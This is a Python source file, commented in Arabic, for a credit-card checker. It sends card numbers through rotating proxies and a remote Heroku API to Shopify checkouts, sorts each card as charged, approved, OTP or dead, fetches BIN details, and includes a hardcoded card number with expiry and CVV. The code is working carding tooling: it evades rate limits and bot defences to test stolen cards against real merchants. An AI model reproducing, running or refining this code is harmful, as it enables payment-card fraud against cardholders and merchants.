import requests
import random
import time
import os
import re
import json
import logging
import threading
from datetime import datetime

# --- إعدادات الـ API الجديد باسم Fady ---
CHECKER_API_URL = 'https://elmejor-0a49bbde82dd.herokuapp.com/'

BASE_DIR = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if os.path.isdir(os.path.join(BASE_DIR, "data")):
    BASE_DIR = os.path.join(BASE_DIR, "data")
SITES_FILE = os.path.join(BASE_DIR, 'sites.txt')
PROXY_FILE = os.path.join(BASE_DIR, 'proxy.txt')

# Fallback for proxies.txt if proxy.txt is empty
if not os.path.exists(PROXY_FILE) or os.path.getsize(PROXY_FILE) == 0:
    alt_proxy = os.path.join(BASE_DIR, 'proxies.txt')
    if os.path.exists(alt_proxy):
        PROXY_FILE = alt_proxy

# Cache for sites and proxies
_sites_cache = []
_proxies_cache = []
_cache_lock = threading.Lock()

# نظام تبريد البروكسيات (Proxy Cooling)
# لتجنب حذف البروكسيات عند حدوث 429، نقوم بوضعها في "فترة راحة"
proxy_cooling_dict = {} # {proxy_str: cooldown_end_time}
cooling_lock = threading.Lock()

def get_file_lines(filepath, silent=False):
    if not os.path.exists(filepath):
        if not silent: print(f"[FILE ERROR] {filepath} not found!")
        return []
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            lines = [line.strip() for line in f if line.strip()]
            if not silent: print(f"[FILE LOAD] Loaded {len(lines)} lines from {os.path.basename(filepath)}")
            return lines
    except Exception as e:
        if not silent: print(f"[FILE ERROR] Error reading {filepath}: {e}")
        return []

def load_sites(force_reload=False):
    global _sites_cache
    with _cache_lock:
        if not _sites_cache or force_reload:
            _sites_cache = get_file_lines(SITES_FILE)
        return _sites_cache

def load_proxies(force_reload=False):
    global _proxies_cache
    with _cache_lock:
        if not _proxies_cache or force_reload:
            _proxies_cache = get_file_lines(PROXY_FILE)
        return _proxies_cache

# Initial load
load_sites()
load_proxies()

SITE_DEAD_INDICATORS = (
    'invalid url', 'site dead', 'http 404', 'domain name not found',
    'name or service not known', 'site errors',
    'all products sold out', 'failed to detect product', 'malformed input',
    'url rejected', 'handle error', 'not shopify', '404', 'site not supported',
    'no valid products', 'failed to get session token', 'site requires login',
    'no valid payment method found', '401', '402', '410', 'product id is empty',
    'Cart failed with status 400', 'Site Error',
    # parsing / flow-changed site errors
    'not enough values to unpack',
    'could not extract session id',
    'could not extract signedhandles',
    'could not extract delivery handle',
    'cart permalink returned 410',
    'payment flexibility terms id mismatch',
    'this item may not be purchased by itself',
    'not possible to purchase only shiptection',
    'the sum of proposed payments cannot cover',
    'order subtotal is less than',
    'the minimum value for your order is',
)

RETRY_INDICATORS = (
    'cloudflare', 'captcha_required', 'captcha required', 'access denied',
    'connection failed', 'timed out', 'timeout', 'empty reply', 'tlsv1 alert',
    'ssl routines', 'openssl ssl_connect', 'ssl error', 'unreachable',
    '502', '503', '504', 'bad gateway', 'service unavailable', 'gateway timeout',
    '403',  # possible IP flag → retry with another proxy before removing site
    'network error', 'connection reset', 'no_session_token', 'tokenize_fail',
    'failed to create checkout', 'failed to tokenize card', 'failed to get proposal data',
    'receipt id is empty', 'handle is empty', 'product id is empty', 'Status: 429',
    'max retries exceeded', 'connectionpool', 'new connection failed',
    'could not resolve', 'name resolution', 'httpconnectionpool',
    'httpsconnectionpool', 'read timeout', 'connect timeout', 'network is unreachable',
    'api/network error', 'Server is busy'
)

file_lock = threading.Lock()

# ── Proxy failure counter (survive one-off timeouts) ─────────
_proxy_fail_count = {}
_proxy_fail_lock = threading.Lock()


def note_proxy_failure(proxy, threshold=2):
    """يرجع True لو البروكسي استحق الحذف (فشل threshold مرات متتالية)."""
    if not proxy:
        return False
    with _proxy_fail_lock:
        n = _proxy_fail_count.get(proxy, 0) + 1
        _proxy_fail_count[proxy] = n
        if n >= threshold:
            _proxy_fail_count.pop(proxy, None)
            return True
        return False


def note_proxy_success(proxy):
    if not proxy:
        return
    with _proxy_fail_lock:
        _proxy_fail_count.pop(proxy, None)


def remove_dead_proxy(proxy):
    try:
        with file_lock:
            proxies = get_file_lines(PROXY_FILE, silent=True)
            if proxy in proxies:
                proxies.remove(proxy)
                with open(PROXY_FILE, 'w', encoding='utf-8') as f:
                    for p in proxies:
                        f.write(f"{p}\n")
                print(f"[PROXY CLEANUP] Removed dead proxy: {proxy}")
                load_proxies(force_reload=True)
    except Exception as e:
        print(f"[PROXY CLEANUP] Error removing proxy: {e}")

def cool_down_proxy(proxy, seconds=120):
    """يضع البروكسي في فترة راحة بدلاً من حذفه"""
    with cooling_lock:
        proxy_cooling_dict[proxy] = time.time() + seconds
        print(f"[PROXY COOLING] Proxy {proxy} is resting for {seconds}s due to 429.")

def get_available_proxies():
    """يرجع قائمة بالبروكسيات الجاهزة للعمل (ليست في فترة راحة)"""
    all_proxies = load_proxies()
    now = time.time()
    with cooling_lock:
        # تنظيف البروكسيات التي انتهت فترة راحتها
        for p in list(proxy_cooling_dict.keys()):
            if now > proxy_cooling_dict[p]:
                del proxy_cooling_dict[p]
        
        available = [p for p in all_proxies if p not in proxy_cooling_dict]
        
        # إذا كانت كل البروكسيات في فترة راحة، نرجعها كلها لكي لا يتوقف الفحص
        if not available:
            return all_proxies
        return available

def remove_dead_site(site):
    try:
        with file_lock:
            sites = get_file_lines(SITES_FILE, silent=True)
            if site in sites:
                sites.remove(site)
                with open(SITES_FILE, 'w', encoding='utf-8') as f:
                    for s in sites:
                        f.write(f"{s}\n")
                print(f"[SITE CLEANUP] Removed dead site: {site}")
                load_sites(force_reload=True)
    except Exception as e:
        print(f"[SITE CLEANUP] Error removing site: {e}")

def is_dead_site_error(error_msg):
    if not error_msg: return False
    error_lower = str(error_msg).lower()
    return any(keyword in error_lower for keyword in SITE_DEAD_INDICATORS)

def is_retry_error(error_msg):
    if not error_msg: return True
    error_lower = str(error_msg).lower()
    return any(keyword in error_lower for keyword in RETRY_INDICATORS)

def check_card_sync(card, site, proxy, silent=False):
    try:
        qs = card
        if proxy:
            qs += f"&proxy={proxy}"
        url = f"{CHECKER_API_URL}?{qs}"
        # Heroku H12 يقطع أي طلب بعد 30s — خليك تحته
        resp = requests.get(url, timeout=25)

        if resp.status_code in (429, 503):
            return {'status': 'Retry Error', 'message': 'Server Busy or Rate Limit',
                    'card': card, 'retry': True, 'proxy': proxy, 'site': site}

        raw = resp.json()

        # schema الـ Go endpoint — ندعم أكثر من شكل لحد ما نتأكد
        status    = raw.get('status') or raw.get('Status') or raw.get('result') or ''
        msg       = raw.get('message') or raw.get('Response') or raw.get('msg') or json.dumps(raw, ensure_ascii=False)
        price     = raw.get('price') or raw.get('Price') or '-'
        gate      = raw.get('gateway') or raw.get('Gate') or 'Shopify'
        used_site = raw.get('site') or raw.get('site_used') or site

        if not silent or not is_retry_error(msg):
            print(f"+++ [RESULT] Card: {card} | Site: {used_site} | Response: {msg}")
            print("-" * 30)

        base = {'card': card, 'site': used_site, 'proxy': proxy, 'gateway': gate, 'price': price}

        low = str(msg).lower()
        st  = str(status).lower()

        if is_dead_site_error(msg) or st in ('siteerror', 'site_error'):
            return {**base, 'status': 'Site Error', 'message': msg, 'retry': False}
        if is_retry_error(msg) or '429' in low:
            return {**base, 'status': 'Retry Error', 'message': msg, 'retry': True}
        otp_hit = any(k in low for k in ('otp', 'challenge', '3ds', 'action_required', 'actionrequired', 'verification'))
        if st == 'charged':
            return {**base, 'status': 'Charged', 'message': msg}
        if st in ('approved', 'otp', 'challenge', 'action_required', 'actionrequired', '3ds') or otp_hit:
            final = 'OTP_REQUIRED 🔑' if otp_hit else msg
            return {**base, 'status': 'Approved', 'message': final}
        return {**base, 'status': 'Dead', 'message': msg}

    except Exception as e:
        return {'status': 'API Error', 'message': f'API/Network Error: {e}',
                'card': card, 'retry': True, 'proxy': proxy, 'site': site}
def check_card_with_retry_sync(card, sites, proxies, max_retries=10, stop_checker=None):
    last_result = None
    if not sites or not proxies: return {'status': 'Dead', 'message': 'No sites/proxies', 'card': card}
    
    for attempt in range(max_retries):
        if stop_checker and stop_checker():
            return {'status': 'Dead', 'message': 'Stopped by user', 'card': card}
        # نستخدم البروكسيات المتاحة فقط
        available_proxies = get_available_proxies()
        if not available_proxies: available_proxies = proxies # fallback if all cooling
        
        site = random.choice(sites)
        proxy = random.choice(available_proxies)
        
        result = check_card_sync(card, site, proxy, silent=(attempt > 0))
        
        # إذا كانت النتيجة "Retry Error" أو "Site Error" أو "API Error"، نعيد المحاولة
        status = result.get('status')
        res_msg = str(result.get('message', '')).lower()
        
        # تحديد ما إذا كان الخطأ يستوجب إعادة المحاولة (خطأ تقني وليس نتيجة كارت)
        is_technical_error = (
            status in ['Retry Error', 'Site Error', 'API Error'] or
            'proxy' in res_msg or
            'timeout' in res_msg or
            'connection' in res_msg or
            '429' in res_msg or
            re.match(r'step \d+ failed', res_msg) is not None
        )
        
        if not is_technical_error:
            # إذا حصلنا على نتيجة فعلية (Charged, Approved, Dead)، نرجع النتيجة فوراً
            return result
        
        # إذا كان الخطأ 429، نبرد البروكسي
        if '429' in res_msg or 'step 0 failed' in res_msg:
            cool_down_proxy(proxy, seconds=180)
            
        last_result = result
        # انتظار بسيط قبل إعادة المحاولة — وبيحترم الـ stop
        wait_t = random.uniform(1, 2)
        if stop_checker:
            # لو المستخدم ضغط Stop أثناء الانتظار، نطلع فوراً
            import threading as _th
            _stop_evt = getattr(stop_checker, '__self__', None)
            if _stop_evt is not None and hasattr(_stop_evt, '_stop_event'):
                if _stop_evt._stop_event.wait(wait_t):
                    return {'status': 'Dead', 'message': 'Stopped by user', 'card': card}
            else:
                time.sleep(wait_t)
        else:
            time.sleep(wait_t)
    return last_result if last_result else {'status': 'Dead', 'message': 'Max retries exceeded', 'card': card}

def get_bin_info_sync(card_number):
    try:
        bin_number = card_number[:6]
        res = requests.get(f'https://bins.antipublic.cc/bins/{bin_number}', timeout=10 )
        if res.status_code != 200: return '-', '-', '-', '-', '-', ''
        data = res.json()
        return (data.get('brand', '-'), data.get('type', '-'), data.get('level', '-'), data.get('bank', '-'), data.get('country_name', '-'), data.get('country_flag', ''))
    except: return '-', '-', '-', '-', '-', ''

# ── Proxy health via Shopify endpoint ───────────────────────
# أي رسالة فيها كلمة من دول = البروكسي/الشبكة فشلت (مش رد بطاقة)
_PROXY_DEAD_PATTERNS = (
    'connection', 'timed out', 'timeout', 'max retries', 'httpconnectionpool',
    'httpsconnectionpool', 'connection refused', 'connection reset',
    'step 0 failed', 'failed to perform', 'curl:', 'tunnel', 'proxy',
    'unreachable', 'name resolution', 'no route', 'network error',
    'connect timeout', 'read timeout', 'ssl error', 'handshake',
    'bad gateway', 'service unavailable', 'recv failure',
)

# أي رسالة فيها كلمة من دول = البروكسي شغال والبطاقة اتفحصت (حتى لو declined)
_PROXY_ALIVE_SIGNALS = (
    'declined', 'insufficient', 'cvv', 'expired', 'invalid', 'do not honor',
    'otp', '3ds', 'challenge', 'approved', 'charged', 'processor',
    'authorized', 'card', 'amount', 'charge', 'gateway',
)


def test_proxy_sync(proxy, timeout=12):
    """
    فحص بروكسي عبر Heroku Shopify endpoint.
    - البطاقة المستخدمة dead-card ثابت (متسببش charge)
    - التصنيف بيعتمد على *طبيعة الرسالة* (network vs card verdict)
      مش على وجود كلمة 'proxy' بس
    - 12s timeout (Heroku H12=30s، فآمن)
    """
    if not proxy:
        return {'proxy': proxy, 'status': 'dead', 'reason': 'empty'}

    test_card = "4247210017708777|05|2028|611"
    try:
        resp = requests.get(
            f"{CHECKER_API_URL}?{test_card}&proxy={proxy}",
            timeout=timeout
        )
        if resp.status_code in (429, 503):
            return {'proxy': proxy, 'status': 'unknown',
                    'reason': f'api {resp.status_code} — retry later'}

        raw = resp.json()
        msg = str(raw.get('message') or raw.get('Response') or '').lower()
        status = str(raw.get('status') or raw.get('Status') or '').lower()

        if any(p in msg for p in _PROXY_DEAD_PATTERNS):
            return {'proxy': proxy, 'status': 'dead', 'reason': msg[:80]}

        if any(s in msg for s in _PROXY_ALIVE_SIGNALS) \
                or status in ('declined', 'dead', 'approved', 'charged'):
            return {'proxy': proxy, 'status': 'alive'}

        return {'proxy': proxy, 'status': 'alive',
                'reason': f'unknown: {msg[:60]}'}

    except requests.exceptions.Timeout:
        return {'proxy': proxy, 'status': 'dead', 'reason': 'client timeout'}
    except Exception as e:
        return {'proxy': proxy, 'status': 'dead', 'reason': str(e)[:80]}


def test_proxies_batch(proxies, workers=10, timeout=12):
    """
    فحص متوازي عبر Heroku. بطيء بطبيعته (كل بروكسي = request كامل)،
    فاستخدمه كـfallback فقط بعد الفحص المحلي.
    """
    import concurrent.futures as cf

    def _one(p):
        t0 = time.time()
        r = test_proxy_sync(p, timeout=timeout)
        r['latency_ms'] = int((time.time() - t0) * 1000)
        return r

    out = []
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        for r in ex.map(_one, proxies):
            out.append(r)
    return out

def test_site_sync(site, proxy):
    test_card = "4247210017708777|05|2028|611"
    try:
        params = {'cc': test_card, 'site': site, 'proxy': proxy}
        resp = requests.get(CHECKER_API_URL, params=params, timeout=25)
        raw = resp.json()
        response_msg = raw.get('Response', '').lower()
        if is_dead_site_error(response_msg) or raw.get('Status') == "SiteError": return {'site': site, 'status': 'dead', 'reason': response_msg}
        return {'site': site, 'status': 'alive'}
    except Exception as e: return {'site': site, 'status': 'dead', 'reason': str(e)}
